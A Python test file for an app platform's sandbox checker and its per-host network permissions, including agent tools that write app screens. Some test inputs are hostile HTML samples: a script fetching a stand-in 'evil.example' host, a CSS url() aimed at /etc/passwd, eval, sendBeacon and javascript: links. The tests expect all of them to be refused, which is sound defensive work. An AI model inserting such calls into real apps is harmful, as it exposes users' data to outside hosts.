"""Free-form parts: the check that refuses what reaches past the sandbox, and the tools an app may use, granted like an agent's."""

from datetime import date

import httpx
import pytest
from fastapi.testclient import TestClient

from medra.apps.book import AppBook
from medra.apps.sandbox import sandbox_faults
from medra.apps.template import load_templates
from medra.harness.manifest import AppCaller, Grant, Permission, decide, decide_call, network_tool
from medra.server import create_app
from medra.settings import Settings
from medra.tools.net import host_of, net_tools
from medra.tools.registry import define
from medra.harness.manifest import Effect

LIMIT = 120_000


@pytest.mark.parametrize(
    "html",
    [
        '<script>fetch("https://evil.example/x")</script>',
        '<img src="http://example.com/a.png">',
        '<img src="//example.com/a.png">',
        "<style>body { background: url(/etc/passwd) }</style>",
        '<style>@import "x.css";</style>',
        '<iframe srcdoc="x"></iframe>',
        '<script src="x.js"></script>',
        '<link rel="stylesheet" href="x.css">',
        '<meta http-equiv="refresh" content="0">',
        "<script>new WebSocket('wss://x')</script>",
        "<script>eval('1')</script>",
        "<script>new Function('return 1')</script>",
        "<script>localStorage.x = 1</script>",
        "<script>window.open('x')</script>",
        "<script>location.href = 'x'</script>",
        "<script>top.location = 'x'</script>",
        "<a href=\"javascript:alert(1)\">x</a>",
        "<script>navigator.sendBeacon('x')</script>",
        "<script>MedraHost.post('{}')</script>",
    ],
)
def test_a_part_that_reaches_past_the_sandbox_is_refused(html):
    assert sandbox_faults(html, LIMIT), html


def test_a_part_may_reach_only_the_hosts_it_declares():
    html = '<script>fetch("https://api.open-meteo.com/v1/forecast?x=1")</script>'
    assert sandbox_faults(html, LIMIT, ["network:api.open-meteo.com"]) == []
    assert sandbox_faults(html, LIMIT, ["network:other.com"])
    assert sandbox_faults(html, LIMIT, ["network:not a host"])


@pytest.mark.parametrize(
    ("declared", "fine"),
    [
        # Every kind of host, without and with a port (net_rule.declared_place is the one rule; test_net_rule walks it).
        ("network:api.example.com", True),
        ("network:api.example.com:8443", True),
        ("network:homeassistant.local:8123", True),
        ("network:homeassistant.local:8123:write", True),
        ("network:192.168.1.20:8123", True),
        ("network:[fd00::1]:8123", True),
        ("network:nas:9000", True),
        ("network:nas", False),
        ("network:192.168.1.20", False),
        ("network:[fd00::1]", False),
        ("network:ha.local:99999", False),
        # Written another way than the grant it needs: the part is told how.
        ("network:api.example.com:443", False),
    ],
)
def test_an_app_declares_a_host_with_or_without_its_port(declared, fine):
    assert (sandbox_faults("<b>x</b>", LIMIT, [declared]) == []) is fine


def test_an_address_with_a_port_in_a_part_must_be_declared_with_that_port():
    html = '<script>medra.fetch("https://ha.example:8443/api/states")</script>'
    assert sandbox_faults(html, LIMIT, ["network:ha.example:8443"]) == []
    assert any("ha.example:8443" in f for f in sandbox_faults(html, LIMIT, ["network:ha.example"]))
    assert sandbox_faults("<b>x</b>", LIMIT, ["weather", "nope"], known={"weather"}) == ["there is no tool called nope"]
    assert sandbox_faults("x" * 50, 10)


def test_svg_and_css_that_stay_inside_pass():
    html = '<svg xmlns="http://www.w3.org/2000/svg"><circle clip-path="url(#c)"/></svg><style>.a{justify-content:center;background:url(data:image/png;base64,AA)}</style>'
    assert sandbox_faults(html, LIMIT) == []


@pytest.mark.parametrize(
    "html",
    [
        '<script>el.style.backgroundImage = "url(" + src + ")"</script>',
        "<script>el.style.backgroundImage = 'url(' + src + ')'</script>",
        "<script>el.style.backgroundImage = `url(${src})`</script>",
        "<script>el.style.backgroundImage = `url('${src}')`</script>",
        "<script>card.innerHTML = '<i style=\"background-image:url(\\'' + src + '\\')\"></i>'</script>",
    ],
)
def test_a_url_the_script_builds_from_a_picture_it_was_given_passes(html):
    # The food diary's builder spent its steps on this: medra.image gives an address, and the part shows it as a
    # background. The phone's walls check the address when it loads; the check refuses only a literal one.
    assert sandbox_faults(html, LIMIT) == [], html


def test_a_fault_says_where_it_is_so_the_model_need_not_search_the_part():
    html = "<style>\n.a{color:red}\n.b{background:url(img/dish.png)}\n.c{background:url(img/other.png)}\n</style>" + "<b>x</b>" * 200
    [fault] = sandbox_faults(html, LIMIT, quote=30)
    assert fault.startswith("a url() that is not data:, # or a declared https host, at «")
    assert "url(img/dish.png)" in fault and "url(img/other.png" in fault
    # Line breaks are written as app_patch's find takes them.
    assert "\\n.b{background:url(img/dish.png)}\\n" in sandbox_faults(html, LIMIT, quote=60)[0]
    many = sandbox_faults("".join(f"<i style='background:url(p{n}.png)'></i>" for n in range(6)), LIMIT, quotes=2)[0]
    assert many.count("«") == 2 and many.endswith("and 4 more")


def test_every_part_of_every_template_passes_and_has_a_design_brief():
    for t in load_templates().values():
        for name, html in t.part_html.items():
            assert sandbox_faults(html, LIMIT, t.tools) == [], (t.id, name)
            assert "Design brief:" in html, (t.id, name)


def test_an_app_has_its_own_data_and_must_be_granted_the_rest():
    own = define("app_data", "Data", "x", {}, Effect.WRITE, lambda a: None)
    weather = define("weather", "Weather", "x", {}, Effect.READ, lambda a: None)
    caller = AppCaller(id="agua", tools=["app_data", "weather", "network:api.open-meteo.com"], grants=[Grant(tool="app:agua", permission=Permission.ALLOW)])
    assert decide_call(caller, own.tool, "app:agua") is Permission.ALLOW
    assert decide_call(caller, own.tool, "app:otra") is Permission.ASK  # another app's data is not its own
    assert decide(caller, weather.tool) is Permission.ASK  # even a read: an app with a network could send what it reads
    assert decide(caller, network_tool("api.open-meteo.com")) is Permission.ASK
    assert decide(caller, network_tool("elsewhere.com")) is Permission.DENY  # not declared, so not its tool
    granted = caller.model_copy(update={"grants": [*caller.grants, Grant(tool="network:api.open-meteo.com", permission=Permission.ALLOW)]})
    assert decide(granted, network_tool("api.open-meteo.com")) is Permission.ALLOW


def test_an_https_host_is_read_strictly():
    assert host_of("https://api.open-meteo.com/v1?x=1") == "api.open-meteo.com"
    for bad in ("http://a.com", "https://user:pw@a.com", "https://a.com:8443/", "file:///etc", "nonsense"):
        assert host_of(bad) is None, bad


@pytest.mark.anyio
async def test_net_fetch_gets_a_body_and_refuses_what_is_not_https():
    transport = httpx.MockTransport(lambda r: httpx.Response(200, text='{"ok": true}'))
    fetch = net_tools(5, 1000, transport)[0]
    assert await fetch.run({"url": "https://api.example.com/x"}) == '{"ok": true}'
    assert "https" in await fetch.run({"url": "http://api.example.com/x"})
    big = net_tools(5, 10, httpx.MockTransport(lambda r: httpx.Response(200, text="x" * 100)))[0]
    assert "larger" in await big.run({"url": "https://api.example.com/x"})


def test_an_app_calls_its_own_tools_and_is_asked_about_the_rest(tmp_path):
    cfg = Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes", agents_dir=tmp_path / "agents")
    with TestClient(create_app(cfg)) as c:
        made = c.post("/apps", json={"template": "hydration", "params": {"what": "Agua"}, "language": "es"}).json()
        app = made["id"]
        # Its own data: granted, and the app comes back with the new figures. The app arg is always the app itself.
        done = c.post(f"/apps/{app}/tools/app_data", json={"args": {"action": "add", "values": {"value": 250}, "app": "someone-else"}})
        assert done.status_code == 200 and done.json()["app"]["data"]["summary"]["today"] == 250
        assert c.post(f"/apps/{app}/tools/app_data", json={"args": {"action": "undo"}}).json()["app"]["data"]["summary"]["today"] == 0
        # A tool it does not declare is refused; a tool that does not exist is a 404.
        refused = c.post(f"/apps/{app}/tools/notes_read", json={"args": {}})
        assert refused.status_code in (403, 404)
        assert c.post(f"/apps/{app}/tools/nope", json={"args": {}}).status_code == 404
        # The fetch through the server is decided by the host: not declared, so denied.
        denied = c.post(f"/apps/{app}/tools/net_fetch", json={"args": {"url": "https://example.com/"}})
        assert denied.status_code == 403 and denied.json()["detail"]["permission"] == "deny"
        listed = {t["name"]: t["permission"] for t in c.get(f"/apps/{app}/tools").json()}
        assert listed == {"app_data": "allow"}


def test_a_declared_host_asks_first_then_follows_the_persons_answer(tmp_path):
    cfg = Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes", agents_dir=tmp_path / "agents")
    book = AppBook(cfg, today=date(2026, 10, 19))
    made = book.create("hydration", {}, lang="es")
    book.set_screen(made["id"], book.get(made["id"])["program"], ["network:api.open-meteo.com"])
    with TestClient(create_app(cfg)) as c:
        ask = c.post(f"/apps/{made['id']}/tools/net_fetch", json={"args": {"url": "https://api.open-meteo.com/v1/x"}})
        assert ask.status_code == 403 and ask.json()["detail"] == {**ask.json()["detail"], "permission": "ask", "tool": "network:api.open-meteo.com"}
        assert c.post(f"/apps/{made['id']}/grants", json={"tool": "network:api.open-meteo.com", "permission": "deny"}).json()["grants"] == [{"tool": "network:api.open-meteo.com", "permission": "deny"}]
        assert c.post(f"/apps/{made['id']}/tools/net_fetch", json={"args": {"url": "https://api.open-meteo.com/v1/x"}}).json()["detail"]["permission"] == "deny"
        assert c.post(f"/apps/{made['id']}/grants", json={"tool": "network:api.open-meteo.com"}).json()["grants"] == []
        assert c.post(f"/apps/{made['id']}/grants", json={"tool": "network:not-declared.com", "permission": "allow"}).status_code == 400


def test_an_app_reaches_one_of_the_persons_hosts_on_its_port(tmp_path):
    from medra.net_rule import Connection, HostBook

    cfg = Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes", agents_dir=tmp_path / "agents", connectors_dir=tmp_path / "connectors")
    HostBook(cfg.connectors_dir).add(Connection(name="home_assistant", scheme="http", host="ha.example", port=8123, private=True, path_prefixes=["/api/states"]))
    book = AppBook(cfg, today=date(2026, 10, 19))
    made = book.create("hydration", {}, lang="es")
    book.set_screen(made["id"], book.get(made["id"])["program"], ["network:ha.example:8123"])
    with TestClient(create_app(cfg)) as c:
        ask = c.post(f"/apps/{made['id']}/tools/net_fetch", json={"args": {"url": "http://ha.example:8123/api/states"}})
        assert ask.status_code == 403 and ask.json()["detail"]["permission"] == "ask" and ask.json()["detail"]["tool"] == "network:ha.example:8123"
        # Another port of the same host is another place: never covered by this declaration, and refused.
        other = c.post(f"/apps/{made['id']}/tools/net_fetch", json={"args": {"url": "http://ha.example:9000/x"}})
        assert other.status_code in (400, 403)


@pytest.mark.anyio
async def test_the_network_tool_adds_a_hosts_key_that_nobody_else_sees():
    seen = {}

    def answer(request):
        seen.update(request.headers)
        return httpx.Response(200, text="ok")

    fetch = net_tools(5, 1000, httpx.MockTransport(answer), secrets={"api.example.com": {"X-Api-Key": "s3cret"}})[0]
    assert await fetch.run({"url": "https://api.example.com/x"}) == "ok"
    assert seen["x-api-key"] == "s3cret"
    assert fetch.scope({"url": "https://api.example.com/x"}) == "network:api.example.com"


def test_an_agent_is_asked_per_host_and_per_app():
    from medra.harness.manifest import AgentManifest

    agent = AgentManifest(id="a", name="A", icon="bot", description="x", tools=["net_fetch", "app_data"], grants=[Grant(tool="network:api.open-meteo.com", permission=Permission.ALLOW)])
    fetch = net_tools(5, 1000)[0]
    assert decide_call(agent, fetch.tool, "network:api.open-meteo.com") is Permission.ALLOW
    assert decide_call(agent, fetch.tool, "network:elsewhere.com") is Permission.ASK


@pytest.mark.anyio
async def test_an_agent_can_write_an_apps_own_screen_and_a_faulty_one_is_not_kept(tmp_path):
    from medra.check import library_check
    from medra.tools.apps import apps_tools

    settings = Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes")
    book = AppBook(settings, today=date(2026, 10, 19))
    check = library_check(settings)
    tools = {t.tool.name: t for t in apps_tools(book, check, {"app_data", "net_fetch"})}
    starter = await tools["app_starter"].run({"template": "meditation", "language": "es"})
    assert "{{part.session}}" in starter and "Design brief:" in starter and "length_minutes" in starter
    own = 'root = Reply([sky, stats])\nsky = Sandbox("<canvas></canvas><script>medra.ready.then(function(c){})</script>", "Cielo", null, "background")\nstats = Stat({{text.today}}, {{data.today_text}})'
    said = await tools["app_make"].run({"template": "meditation", "params": {"what": "Calma"}, "language": "es", "screen": own})
    assert "screen you wrote" in said
    assert book.get("calma")["program"].startswith("root = Reply([sky, stats])")
    if check is not None:
        bad = 'root = Reply([sky])\nsky = Sandbox("<script>fetch(\\"https://evil.example\\")</script>")'
        said = await tools["app_make"].run({"template": "counter", "params": {"what": "Correr"}, "language": "es", "screen": bad})
        assert "not kept" in said and "evil.example" in said
        assert "evil.example" not in book.get("correr")["program"]  # it went back to the template's screen
    wrong = await tools["app_make"].run({"template": "mood", "params": {"what": "Diario"}, "language": "es", "screen": "root = Reply([x])\nx = Stat({{data.nope}}, \"1\")"})
    assert "not kept" in wrong


def test_phrases_keep_their_own_commas(tmp_path):
    book = AppBook(Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes"), today=date(2026, 10, 19))
    made = book.create("meditation", {"phrases": "Respira, despacio\nYa has estudiado; confía | Suelta"}, lang="es")
    assert made["params"]["phrases"] == "Respira, despacio | Ya has estudiado | confía | Suelta"
    assert made["data"]["summary"]["phrases"] == ["Respira, despacio", "Ya has estudiado", "confía", "Suelta"]


def test_every_tool_says_where_it_comes_from():
    from medra.harness.manifest import tool_meta
    from medra.tools.catalogue import build_tools

    for name, entry in build_tools(Settings()).items():
        assert tool_meta(entry.tool).origin == "builtin", name
    assert tool_meta(network_tool("api.open-meteo.com")).origin == "network"


def test_a_reminder_is_set_through_its_tool(tmp_path):
    book = AppBook(Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes"), today=date(2026, 10, 19))
    made = book.create("meditation", {}, lang="es")
    assert made["reminder"]["on"] is False
    now = book.set_reminder(made["id"], {"on": True, "at": "7:30"})
    assert now["reminder"]["on"] is True and now["reminder"]["times"] == ["07:30"]
    water = book.create("hydration", {}, lang="es")
    assert book.set_reminder(water["id"], {"every": 3, "start": "10:00", "end": "16:00"})["reminder"]["times"] == ["10:00", "13:00", "16:00"]


def test_an_app_made_before_its_template_grew_still_opens(tmp_path):
    import json

    book = AppBook(Settings(apps_dir=tmp_path / "apps", notes_dir=tmp_path / "notes"), today=date(2026, 10, 19))
    made = book.create("hydration", {}, lang="es")
    file = tmp_path / "apps" / f"{made['id']}.json"
    kept = json.loads(file.read_text())
    reminder = book.templates["hydration"].reminder
    for name in (reminder.switch, reminder.every, reminder.start, reminder.end):
        kept["params"].pop(name, None)
    file.write_text(json.dumps(kept))
    opened = book.get(made["id"])
    assert opened["reminder"]["times"] == made["reminder"]["times"]
